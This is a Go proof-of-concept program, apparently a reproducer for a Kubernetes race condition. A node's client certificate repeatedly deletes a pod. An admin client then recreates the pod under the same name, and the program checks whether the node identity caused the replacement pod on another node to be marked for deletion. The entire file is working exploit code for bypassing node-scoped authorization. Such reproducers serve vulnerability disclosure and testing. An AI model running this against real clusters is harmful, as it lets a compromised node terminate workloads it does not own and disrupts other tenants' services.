package main

import (
	"bytes"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strconv"
	"sync"
	"sync/atomic"
	"time"
)

func readFile(path string) []byte {
	b, err := os.ReadFile(path)
	if err != nil {
		fmt.Fprintf(os.Stderr, "read %s: %v\n", path, err)
		os.Exit(2)
	}
	return b
}

func makeClient(caPath, certPath, keyPath string, maxConns int) *http.Client {
	pair, err := tls.X509KeyPair(readFile(certPath), readFile(keyPath))
	if err != nil {
		fmt.Fprintf(os.Stderr, "load client certificate/key: %v\n", err)
		os.Exit(2)
	}
	roots := x509.NewCertPool()
	if !roots.AppendCertsFromPEM(readFile(caPath)) {
		fmt.Fprintln(os.Stderr, "failed to load cluster CA")
		os.Exit(2)
	}
	return &http.Client{
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{
				RootCAs:      roots,
				Certificates: []tls.Certificate{pair},
				MinVersion:   tls.VersionTLS12,
			},
			MaxIdleConns:        maxConns,
			MaxIdleConnsPerHost: maxConns,
			IdleConnTimeout:     10 * time.Second,
		},
		Timeout: 3 * time.Second,
	}
}

func responseField(raw []byte, parent, field string) string {
	var doc map[string]any
	if json.Unmarshal(raw, &doc) != nil {
		return ""
	}
	value, ok := doc[parent].(map[string]any)
	if !ok {
		return ""
	}
	s, _ := value[field].(string)
	return s
}

func main() {
	if len(os.Args) != 13 {
		fmt.Fprintln(os.Stderr, "usage: race-delete <server> <ca> <node-cert> <node-key> <admin-cert> <admin-key> <namespace> <pod> <old-uid> <duration-seconds> <workers> <replacement-pod-json>")
		os.Exit(2)
	}
	server := os.Args[1]
	caPath := os.Args[2]
	nodeCert := os.Args[3]
	nodeKey := os.Args[4]
	adminCert := os.Args[5]
	adminKey := os.Args[6]
	namespace := os.Args[7]
	podName := os.Args[8]
	oldUID := os.Args[9]
	durationSeconds, _ := strconv.Atoi(os.Args[10])
	workers, _ := strconv.Atoi(os.Args[11])
	replacementBody := readFile(os.Args[12])

	nodeClient := makeClient(caPath, nodeCert, nodeKey, workers*2)
	adminClient := makeClient(caPath, adminCert, adminKey, 4)

	deleteURL := fmt.Sprintf("%s/api/v1/namespaces/%s/pods/%s", server, namespace, podName)
	createURL := fmt.Sprintf("%s/api/v1/namespaces/%s/pods", server, namespace)
	bodyImmediate := []byte(`{"apiVersion":"v1","kind":"DeleteOptions","gracePeriodSeconds":0}`)
	bodyGraceful := []byte(`{"apiVersion":"v1","kind":"DeleteOptions","gracePeriodSeconds":30}`)
	deadline := time.Now().Add(time.Duration(durationSeconds) * time.Second)

	var useGraceful atomic.Bool
	var replacementStarted atomic.Bool
	var replacementUID atomic.Value
	var proofSeen atomic.Bool
	var count200, count403, count404, count429, countOther, countErrors atomic.Int64
	var outputMu sync.Mutex
	var wg sync.WaitGroup
	var observerWG sync.WaitGroup

	recordProof := func(message string) {
		if proofSeen.CompareAndSwap(false, true) {
			fmt.Printf("[PROOF] %s\n", message)
			if marker := os.Getenv("PROOF_MARKER_FILE"); marker != "" {
				_ = os.WriteFile(marker, []byte(message+"\n"), 0600)
			}
		}
	}

	createReplacement := func() {
		createDeadline := time.Now().Add(2 * time.Second)
		for time.Now().Before(createDeadline) {
			req, err := http.NewRequest(http.MethodPost, createURL, bytes.NewReader(replacementBody))
			if err != nil {
				countErrors.Add(1)
				return
			}
			req.Header.Set("Content-Type", "application/json")
			resp, err := adminClient.Do(req)
			if err != nil {
				countErrors.Add(1)
				continue
			}
			raw, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			if resp.StatusCode == http.StatusCreated {
				uid := responseField(raw, "metadata", "uid")
				replacementUID.Store(uid)
				_ = os.WriteFile(os.Getenv("NEW_POD_UID_FILE"), []byte(uid), 0600)
				fmt.Printf("[CREATE] replacement Pod created by in-process admin client: status=%d uid=%s\n", resp.StatusCode, uid)
				observerWG.Add(1)
				go func(candidateUID string) {
					defer observerWG.Done()
					getURL := fmt.Sprintf("%s/api/v1/namespaces/%s/pods/%s", server, namespace, podName)
					for time.Now().Before(deadline) {
						req, err := http.NewRequest(http.MethodGet, getURL, nil)
						if err == nil {
							resp, err := adminClient.Do(req)
							if err == nil {
								raw, _ := io.ReadAll(resp.Body)
								resp.Body.Close()
								if resp.StatusCode == http.StatusOK {
									observedUID := responseField(raw, "metadata", "uid")
									deletionTimestamp := responseField(raw, "metadata", "deletionTimestamp")
									if observedUID == candidateUID && deletionTimestamp != "" {
										recordProof(fmt.Sprintf("Node A identity caused replacement UID=%s on Node B to receive deletionTimestamp=%s", candidateUID, deletionTimestamp))
										return
									}
								}
							}
						}
						time.Sleep(5 * time.Millisecond)
					}
				}(uid)
				return
			}
			if resp.StatusCode != http.StatusConflict {
				fmt.Printf("[CREATE] replacement Pod creation failed: status=%d body=%s\n", resp.StatusCode, string(raw))
				countOther.Add(1)
				return
			}
			time.Sleep(time.Millisecond)
		}
		fmt.Println("[CREATE] replacement Pod creation timed out waiting for old name to disappear")
		countErrors.Add(1)
	}

	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for time.Now().Before(deadline) {
				body := bodyImmediate
				if useGraceful.Load() {
					body = bodyGraceful
				}
				req, err := http.NewRequest(http.MethodDelete, deleteURL, bytes.NewReader(body))
				if err != nil {
					countErrors.Add(1)
					continue
				}
				req.Header.Set("Content-Type", "application/json")
				resp, err := nodeClient.Do(req)
				if err != nil {
					countErrors.Add(1)
					continue
				}
				raw, _ := io.ReadAll(resp.Body)
				resp.Body.Close()

				switch resp.StatusCode {
				case http.StatusOK, http.StatusAccepted:
					count200.Add(1)
					uid := responseField(raw, "details", "uid")
					if uid == "" {
						uid = responseField(raw, "metadata", "uid")
					}
					deletionTimestamp := responseField(raw, "metadata", "deletionTimestamp")

					if uid == oldUID {
						useGraceful.Store(true)
						if replacementStarted.CompareAndSwap(false, true) {
							// Create the replacement synchronously from the same
							// process as the first successful old-Pod DELETE response.
							// This removes Shell/kubectl latency from the stale-lister window.
							createReplacement()
						}
					}

					if candidate, ok := replacementUID.Load().(string); ok && candidate != "" && uid == candidate {
						recordProof(fmt.Sprintf("Node A DELETE response identified replacement UID=%s (deletionTimestamp=%s)", candidate, deletionTimestamp))
					}

					outputMu.Lock()
					f, openErr := os.OpenFile(os.Getenv("RESULTS_FILE"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0600)
					if openErr == nil {
						_, _ = fmt.Fprintf(f, "%s,%d,%s,%s\n", time.Now().Format(time.RFC3339Nano), resp.StatusCode, uid, deletionTimestamp)
						_ = f.Close()
					}
					outputMu.Unlock()
				case http.StatusForbidden:
					count403.Add(1)
				case http.StatusNotFound:
					count404.Add(1)
				case http.StatusTooManyRequests:
					count429.Add(1)
				default:
					countOther.Add(1)
				}
			}
		}()
	}

	wg.Wait()
	observerWG.Wait()
	nodeClient.CloseIdleConnections()
	adminClient.CloseIdleConnections()
	fmt.Printf("[RACE] HTTP 200/202=%d 403=%d 404=%d 429=%d other=%d errors=%d\n",
		count200.Load(), count403.Load(), count404.Load(), count429.Load(), countOther.Load(), countErrors.Load())
	if proofSeen.Load() {
		fmt.Printf("[RESULT] Node A identity caused cross-node Pod termination for %s\n", podName)
		os.Exit(0)
	}
	fmt.Printf("[NO-REPRO] replacement UID was not observed with deletionTimestamp in this %d second attempt\n", durationSeconds)
	os.Exit(1)
}
